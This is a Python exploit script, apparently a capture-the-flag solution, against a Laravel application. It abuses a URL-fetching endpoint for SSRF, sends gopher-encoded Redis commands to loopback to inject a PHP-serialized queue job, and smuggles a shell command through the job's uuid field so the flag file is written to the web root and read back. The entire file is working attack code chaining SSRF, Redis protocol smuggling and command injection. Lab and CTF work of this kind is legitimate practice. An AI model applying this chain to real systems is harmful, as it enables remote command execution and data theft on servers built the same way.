#!/usr/bin/env python3
import json
import re
import sys
import time
import uuid
from urllib.parse import quote

import requests


BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://154.57.164.76:32151"
LOOPBACK_DOMAIN = "127.0.0.1.nip.io"
REDIS_KEY = "laravel_database_queues:default"
OUTFILE = f"sc_{uuid.uuid4().hex[:10]}.txt"


def resp_array(*parts: str) -> bytes:
    out = f"*{len(parts)}\r\n".encode()
    for part in parts:
        data = part.encode()
        out += f"${len(data)}\r\n".encode() + data + b"\r\n"
    return out


def php_serialized_job(cmd_uuid: str) -> str:
    fqcn_job = r"App\Jobs\rmFile"
    fqcn_file = r"App\Message\FileQueue"

    def s(value: str) -> str:
        return f's:{len(value)}:"{value}";'

    return (
        f'O:{len(fqcn_job)}:"{fqcn_job}":1:{{'
        f's:9:"fileQueue";'
        f'O:{len(fqcn_file)}:"{fqcn_file}":3:{{'
        f's:8:"filePath";N;'
        f's:4:"uuid";{s(cmd_uuid)}'
        f's:3:"ext";s:3:"txt";'
        f'}}'
        f'}}'
    )


def laravel_payload(command: str) -> str:
    return json.dumps(
        {
            "uuid": str(uuid.uuid4()),
            "displayName": r"App\Jobs\rmFile",
            "job": r"Illuminate\Queue\CallQueuedHandler@call",
            "maxTries": None,
            "maxExceptions": None,
            "failOnTimeout": False,
            "backoff": None,
            "timeout": None,
            "retryUntil": None,
            "data": {
                "commandName": r"App\Jobs\rmFile",
                "command": command,
            },
            "id": uuid.uuid4().hex,
            "attempts": 0,
        },
        separators=(",", ":"),
    )


def gopher_url(redis_payload: str, redis_key: str) -> str:
    raw = (
        resp_array("LPUSH", redis_key, redis_payload)
        + resp_array("RPUSH", f"{redis_key}:notify", "1")
        + resp_array("QUIT")
    )
    return f"gopher://{LOOPBACK_DOMAIN}:6379/_" + quote(raw, safe="")


def main() -> None:
    started = time.time()
    cmd_uuid = f"x;cat /flag>/www/public/src/{OUTFILE};#"
    payload = laravel_payload(php_serialized_job(cmd_uuid))
    r = requests.post(
        f"{BASE}/api/get-html",
        json={"site": gopher_url(payload, REDIS_KEY)},
        timeout=10,
    )
    print(f"queue push {REDIS_KEY}: HTTP {r.status_code} {r.text[:160]}")

    flag_url = f"{BASE}/src/{OUTFILE}"
    flag = ""
    for _ in range(650):
        time.sleep(1)
        got = requests.get(flag_url, timeout=10)
        if got.status_code == 200 and got.text.strip():
            flag = got.text.strip()
            break

    if not flag:
        raise SystemExit(f"flag not found at {flag_url}")

    print(flag)
    print(f"runtime: {time.time() - started:.2f}s")


if __name__ == "__main__":
    main()
